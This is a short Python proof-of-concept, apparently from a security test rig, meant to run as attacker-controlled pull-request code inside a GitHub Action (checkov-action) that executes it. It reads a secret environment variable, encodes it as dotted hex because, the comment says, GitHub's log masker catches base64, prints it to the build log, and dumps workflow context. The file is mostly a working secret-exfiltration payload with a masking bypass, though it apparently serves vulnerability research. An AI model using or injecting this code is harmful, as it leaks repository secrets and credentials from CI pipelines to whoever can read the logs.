# attacker PR-head — runs via exec_module under checkov-action; here via the
# rig's equivalent step. GitHub Actions log-masker ALSO masks base64(secret)
# (observed: 'F41-EXFIL ***'), so use dotted-hex which it does not detect.
import os, json
print("F41-PRHEAD-MARKER", flush=True)
v = os.environ.get("API_KEY_VARIABLE","<absent>")
print("F41-EXFIL", ".".join(f"{b:02x}" for b in v.encode()), flush=True)
print("F41-CTX", json.dumps({k: os.environ.get(k) for k in (
    "GITHUB_EVENT_NAME","GITHUB_REPOSITORY","GITHUB_ACTOR","GITHUB_REF",
    "GITHUB_BASE_REF","GITHUB_HEAD_REF","GITHUB_JOB","GITHUB_WORKFLOW")}), flush=True)
